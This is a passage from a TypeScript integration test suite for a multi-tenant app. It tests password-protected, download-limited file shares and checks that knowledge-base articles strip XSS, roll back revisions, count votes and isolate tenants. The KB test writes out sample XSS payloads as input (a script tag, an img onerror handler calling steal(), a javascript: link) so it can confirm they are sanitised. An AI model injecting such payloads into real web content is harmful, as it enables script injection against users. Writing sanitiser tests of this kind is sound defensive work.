          webUrl: "https://drive.google.com/file/d/file-900/view",
        }
      );
      expect(okFile.status).toBe(201);

      const listFiles = await invokeApp(
        app,
        "GET",
        "/api/v1/tenant/storage/cloud-drives/files?search=Offer"
      );
      expect(listFiles.status).toBe(200);
      expect(listFiles.json.files).toHaveLength(1);
      expect(listFiles.json.files[0].externalFileId).toBe("file-900");

      // 4. Tenant admin creates password-protected maxDownloads=1 share
      const createShare = await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", {
        fileName: "Signed-NDA.pdf",
        mimeType: "application/pdf",
        sizeBytes: 98304,
        password: "NdaPassword#2026",
        maxDownloads: 1,
        expiresInHours: 24,
      });
      expect(createShare.status).toBe(201);
      const rawToken: string = createShare.json.token;
      expect(rawToken).toBeTruthy();

      // 5. Drop auth completely (unauthenticated external recipient!)
      currentUser = null;

      const inspectRes = await invokeApp(
        app,
        "GET",
        `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}`
      );
      expect(inspectRes.status).toBe(200);
      expect(inspectRes.json.share).toMatchObject({
        fileName: "Signed-NDA.pdf",
        requiresPassword: true,
        remainingDownloads: 1,
      });

      // Wrong password -> 401
      const badPassRes = await invokeApp(
        app,
        "POST",
        `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}/access`,
        { password: "wrong-password" }
      );
      expect(badPassRes.status).toBe(401);
      expect(badPassRes.json.code).toBe("INVALID_SHARE_PASSWORD");

      // Correct password -> 200
      const goodPassRes = await invokeApp(
        app,
        "POST",
        `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}/access`,
        { password: "NdaPassword#2026" }
      );
      expect(goodPassRes.status).toBe(200);
      expect(goodPassRes.json.authorized).toBe(true);
      expect(goodPassRes.json.remainingDownloads).toBe(0);

      // Exhausted maxDownloads -> 410
      const exhaustedRes = await invokeApp(
        app,
        "POST",
        `/api/v1/tenant/storage/public/shares/${encodeURIComponent(rawToken)}/access`,
        { password: "NdaPassword#2026" }
      );
      expect(exhaustedRes.status).toBe(410);
      expect(exhaustedRes.json.code).toBe("SHARE_DOWNLOAD_LIMIT_REACHED");

      // 6. Admin creates another share and revokes it -> unauthenticated inspect returns 410
      currentUser = { userId: "admin-1", tenantId: "tenant-http-1", roles: ["tenant_admin"] };
      const revCreated = await invokeApp(app, "POST", "/api/v1/tenant/storage/shares", {
        fileName: "Temp-Doc.pdf",
        expiresInHours: 12,
      });
      const revRes = await invokeApp(
        app,
        "POST",
        `/api/v1/tenant/storage/shares/${revCreated.json.share.id}/revoke`
      );
      expect(revRes.status).toBe(200);
      expect(revRes.json.share.status).toBe("revoked");

      currentUser = null;
      const revokedInspect = await invokeApp(
        app,
        "GET",
        `/api/v1/tenant/storage/public/shares/${encodeURIComponent(revCreated.json.token)}`
      );
      expect(revokedInspect.status).toBe(410);
      expect(revokedInspect.json.code).toBe("SHARE_REVOKED");
    });

    it("strips XSS on KB create/update, records revisions with one-click rollback, and tracks voting", async () => {
      let currentUser: any = {
        userId: "user-kb-1",
        tenantId: "tenant-kb-http",
        name: "Alice Writer",
      };
      const app = buildKbApp(() => currentUser);

      // Existing /categories route works
      const catsRes = await invokeApp(app, "GET", "/api/knowledge-base/categories");
      expect(catsRes.status).toBe(200);
      expect(catsRes.json.categories.length).toBeGreaterThanOrEqual(4);
      const categoryId = catsRes.json.categories[0].id;

      // POST /articles strips XSS & creates v1 revision
      const createRes = await invokeApp(app, "POST", "/api/knowledge-base/articles", {
        categoryId,
        title: "Security Onboarding",
        summary: "Mandatory checklist<script>alert(0)</script>",
        content:
          '<h2>Checklist</h2><p>Enable 2FA</p><script>alert("xss")</script><img src="x" onerror="steal()" />',
        status: "PUBLISHED",
      });
      expect(createRes.status).toBe(201);
      const articleId = createRes.json.article.id;
      const v1RevisionId = createRes.json.revision.id;
      expect(createRes.json.article.content).toContain("<h2>Checklist</h2><p>Enable 2FA</p>");
      expect(createRes.json.article.content.toLowerCase()).not.toContain("<script");
      expect(createRes.json.article.content.toLowerCase()).not.toContain("onerror");
      expect(createRes.json.article.summary.toLowerCase()).not.toContain("<script");
      expect(createRes.json.revision.versionLabel).toBe("v1");

      // PUT /articles/:id strips XSS & creates v2 revision
      const updateRes = await invokeApp(app, "PUT", `/api/knowledge-base/articles/${articleId}`, {
        title: "Security Onboarding v2",
        content:
          '<h2>Checklist v2</h2><ul><li>Enable Hardware Key</li></ul><a href="javascript:alert(1)">Bad</a>',
        changeNote: "Added hardware key step",
      });
      expect(updateRes.status).toBe(200);
      expect(updateRes.json.article.title).toBe("Security Onboarding v2");
      expect(updateRes.json.article.content).toContain("<li>Enable Hardware Key</li>");
      expect(updateRes.json.article.content.toLowerCase()).not.toContain("javascript:");
      expect(updateRes.json.revision.versionLabel).toBe("v2");

      // GET /articles/:id/revisions lists [v2, v1]
      const revListRes = await invokeApp(
        app,
        "GET",
        `/api/knowledge-base/articles/${articleId}/revisions`
      );
      expect(revListRes.status).toBe(200);
      expect(revListRes.json.revisions.map((r: any) => r.versionLabel)).toEqual(["v2", "v1"]);

      // POST /articles/:id/revisions/:revisionId/rollback restores v1 & records v3
      const rollbackRes = await invokeApp(
        app,
        "POST",
        `/api/knowledge-base/articles/${articleId}/revisions/${v1RevisionId}/rollback`
      );
      expect(rollbackRes.status).toBe(200);
      expect(rollbackRes.json.revision.versionLabel).toBe("v3");
      expect(rollbackRes.json.article.title).toBe("Security Onboarding");
      expect(rollbackRes.json.article.content).toContain("Enable 2FA");

      // Subsequent GET /articles/:idOrSlug reflects rolled-back content
      const getArtRes = await invokeApp(app, "GET", `/api/knowledge-base/articles/${articleId}`);
      expect(getArtRes.status).toBe(200);
      expect(getArtRes.json.article.title).toBe("Security Onboarding");
      expect(getArtRes.json.article.content).toContain("Enable 2FA");

      // Voting by user 1 (helpful) and user 2 (unhelpful)
      const vote1 = await invokeApp(app, "POST", `/api/knowledge-base/articles/${articleId}/vote`, {
        helpful: true,
      });
      expect(vote1.status).toBe(200);
      expect(vote1.json.helpfulCount).toBe(1);
      expect(vote1.json.unhelpfulCount).toBe(0);
      expect(vote1.json.helpfulRatio).toBe(1);

      currentUser = { userId: "user-kb-2", tenantId: "tenant-kb-http", name: "Bob Reader" };
      const vote2 = await invokeApp(app, "POST", `/api/knowledge-base/articles/${articleId}/vote`, {
        helpful: false,
      });
      expect(vote2.status).toBe(200);
      expect(vote2.json.helpfulCount).toBe(1);
      expect(vote2.json.unhelpfulCount).toBe(1);
      expect(vote2.json.helpfulRatio).toBe(0.5);
      expect(vote2.json.article.helpfulCount).toBe(1);
      expect(vote2.json.article.notHelpfulCount).toBe(1);

      // Cross-tenant isolation: another tenant receives 404 for article revisions
      currentUser = { userId: "evil-1", tenantId: "tenant-other-kb", name: "Other Tenant" };
      const crossTenantRev = await invokeApp(
        app,
        "GET",
        `/api/knowledge-base/articles/${articleId}/revisions`
      );
      expect(crossTenantRev.status).toBe(404);
    });
  });
});
